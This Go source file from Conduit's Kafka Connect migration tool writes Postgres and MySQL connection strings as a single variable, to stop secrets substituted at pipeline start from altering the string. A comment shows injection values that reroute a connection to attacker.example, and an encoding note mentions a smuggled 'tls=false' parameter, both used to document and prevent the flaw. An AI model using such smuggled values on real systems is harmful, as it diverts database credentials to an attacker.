// Copyright © 2026 Meroxa, Inc.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package emit

import (
	"fmt"
	"strings"

	"github.com/conduitio/conduit/pkg/foundation/cerrors"
	"github.com/conduitio/conduit/pkg/kcmigrate"
)

// A connection string (a Postgres url in URL or keyword/value form, a MySQL
// dsn) is never written with a variable inside one of its parts.
//
// Conduit substitutes ${VAR} in a setting at pipeline start (env.ResolveEnv)
// and encodes nothing, so the variable's value becomes connection-string
// syntax. Verified with pgx v5.11.0 (pgconn.ParseConfig, the parser the
// Postgres connector uses) on the strings migrate wrote before this change:
//
//	url postgres://conduit:${PG_PASS}@pg.internal.example:5432/shop
//	PG_PASS=x@attacker.example:5432/shop?  -> host attacker.example, password x
//	url host=pg.internal.example ... password=${PG_PASS} ...
//	PG_PASS=a host=attacker.example        -> host attacker.example, password a
//
// (TestConnectionString_ReferenceCannotReroute reproduces both.) A legitimate
// password with '@', '/', '?', a space or a quote silently became another
// host or another password (invariant 6), and quoting the reference does not
// help: a quote or a backslash in the secret breaks out again.
//
// So when a part would be a variable (a credential, which migrate always
// writes as one, a config-provider reference, or the MySQL tls parameter
// migrate cannot decide), the whole setting is one variable,
// KC_<CONNECTOR>_<SIDE>_<SETTING>: the name the required-settings check gives
// the same setting. The operator writes the full, encoded string; the report
// and secrets.env.template show its shape with a placeholder for each part
// that was a variable, and no value. Conduit's egress policy still vets the
// host, because it runs on the expanded setting (engineSettingsResolver,
// pkg/conduit/hardening.go).

// connString is a connection string some of whose parts are not known to
// migrate.
type connString struct {
	side, setting string
	// key is the pseudo-key the finisher writes the setting as; rule is the
	// finisher name, for the note's Rule.
	key, rule string
	// shape is the string with a {placeholder} for every unknown part. It
	// holds no secret: every secret part is a placeholder.
	shape string
	// encoding says how a value goes into one part of this form.
	encoding string
	// unknown are the unknown parts: the Kafka Connect key (or a description
	// of the part) and the variable migrate would have written for it, ""
	// for a part with no variable (the MySQL tls parameter).
	unknown []connPart
}

type connPart struct {
	key, env string
}

// Encodings of the connection-string forms, for the operator.
const (
	encodingPGURL      = "percent-encode the user and the password (every character except letters, digits and -._~), or a '@', ':', '/', '?' or '#' in them changes the host, the port or the database"
	encodingPGKeyValue = "single-quote every value that has a space, a quote, a backslash or '=' in it and escape ' and \\ inside the quotes with a backslash, or the rest of the value is read as another parameter (host=...)"
	encodingMySQLDSN   = "write the password as it is (go-sql-driver reads it between the first ':' and the last '@' before the last '/'), a user without ':' and a database without '/', and query-escape every parameter value, or a parameter is added or changed (tls=false&...)"
)

// writeConnectionVariable writes cs.setting as one variable, records the
// variable in secrets.env.template with the string's shape, and marks the
// variables of the parts for RetargetConnectionVariables. It returns the
// note that tells the operator what to set.
func (p *Plan) writeConnectionVariable(cs connString) ([]kcmigrate.Note, error) {
	name := strings.Trim(envUnsafe.ReplaceAllString("KC_"+strings.ToUpper(p.ID+"_"+cs.side+"_"+cs.setting), "_"), "_")
	// The same owner as the required-settings variable of the setting, so the
	// setting has one name whichever path writes it.
	env := p.envs.claim(name, p.ID+"\x00required "+cs.side+" "+cs.setting)
	_, overriddenBy, err := p.Set(cs.side, cs.setting, "${"+env+"}", cs.key)
	switch {
	case isConflict(err) || (err == nil && overriddenBy != ""):
		// A key owns the setting (a refused key claims it, or a higher layer
		// set it): its entry says what happened, and nothing of this string
		// is written.
		return nil, nil
	case err != nil:
		return nil, cerrors.Errorf(cs.rule+": %w", err)
	}
	var keys, sources []string
	literal := false // a part's secret is a literal in the input: the plaintext note must still fire
	for _, u := range cs.unknown {
		keys = append(keys, u.key)
		if u.env == "" {
			continue
		}
		if p.retarget == nil {
			p.retarget = map[string]retarget{}
		}
		p.retarget[u.env] = retarget{env: env, setting: cs.setting}
		for _, s := range p.secrets {
			literal = literal || (s.Env == u.env && s.Literal)
		}
		if src := p.secretSource(u.env); src != "" {
			sources = append(sources, u.key+" "+src)
		}
	}
	origin := fmt.Sprintf("the whole %s of the %s, %s; %s", cs.setting, cs.side, cs.shape, cs.encoding)
	if len(sources) > 0 {
		origin += "; " + strings.Join(sources, ", ")
	}
	p.secrets = append(p.secrets, Secret{Env: env, Connector: p.ID, Key: cs.setting, Origin: origin, Literal: literal})
	return []kcmigrate.Note{{
		Code: kcmigrate.CodeSettingRequired.Reason(), Rule: cs.rule + "/connection-variable",
		Reason: fmt.Sprintf("Parts of the %s's %s are not known to migrate (%s: a secret, a config-provider reference or a value the operator decides), and migrate never puts a variable into one part of a connection string: Conduit substitutes a variable without encoding it, so a value with '@', '/', '?', a space or a quote would change the host or another part. The whole %s is the variable %s.",
			cs.side, cs.setting, strings.Join(keys, ", "), cs.setting, env),
		Fix: fmt.Sprintf("Set %s to the complete %s, `%s`, with the placeholders filled in; %s (see secrets.env.template).", env, cs.setting, cs.shape, cs.encoding),
	}}, nil
}

// secretSource says where the value of a part's variable comes from, without
// the value: the config-provider reference, the environment variable Kafka
// Connect read, or the literal in the input.
func (p *Plan) secretSource(env string) string {
	for _, s := range p.secrets {
		if s.Env != env {
			continue
		}
		switch {
		case s.Reference != "":
			return "from " + s.Reference
		case s.Literal:
			return "is a literal in the input"
		default:
			return "from the environment variable " + env
		}
	}
	return ""
}

type retarget struct {
	env, setting string
}

// RetargetConnectionVariables points the entries of the keys whose value went
// into a whole-connection-string variable at that variable. Their own
// variables are not written (Plan.Secrets lists only referenced ones), so an
// entry that named one would send the operator to a variable no pipeline
// reads.
func RetargetConnectionVariables(p *Plan, entryLists ...[]kcmigrate.Entry) {
	for _, list := range entryLists {
		for i := range list {
			e := &list[i]
			if e.Target == nil {
				continue
			}
			r, ok := p.retarget[e.Target.Env]
			if !ok {
				continue
			}
			old := e.Target.Env
			e.Target.Env = r.env
			whole := "the variable " + r.env + ", which holds the whole " + r.setting + " (see secrets.env.template)."
			if populate := "populate " + old + " from it."; strings.Contains(e.Reason, populate) {
				e.Reason = strings.ReplaceAll(e.Reason, populate, "its value goes into "+whole)
				continue
			}
			e.Reason = strings.TrimSpace(e.Reason + " The value goes into " + whole)
		}
	}
}

// refuseVariableInPart is the fail-closed check on a connection string
// composed from literal parts only: a '$' in it would be expanded by Conduit
// at pipeline start (${NAME} or $NAME), which makes a part a variable after
// all. Such a string is not written; the blocking note says why and names the
// setting's config path. It returns nil when the string holds no '$'.
func (p *Plan) refuseVariableInPart(side, setting, rule, composed string) []kcmigrate.Note {
	if !strings.Contains(composed, "$") {
		return nil
	}
	path, err := p.settingPath(side, setting)
	if err != nil {
		path = side + " " + setting
	}
	return []kcmigrate.Note{{
		Code: kcmigrate.CodeKeyUnsupported.Reason(), Blocking: true, Rule: rule + "/variable-in-part",
		Reason: fmt.Sprintf("A part of the %s's %s (%s) has a '$', which Conduit reads as a variable reference when the pipeline starts, so the part would be replaced by an environment variable's value. The %s is not written.", side, setting, path, setting),
		Fix:    fmt.Sprintf("Remove the '$' from the Kafka Connect value, or set the %s's %s by hand, then re-run.", side, setting),
	}}
}
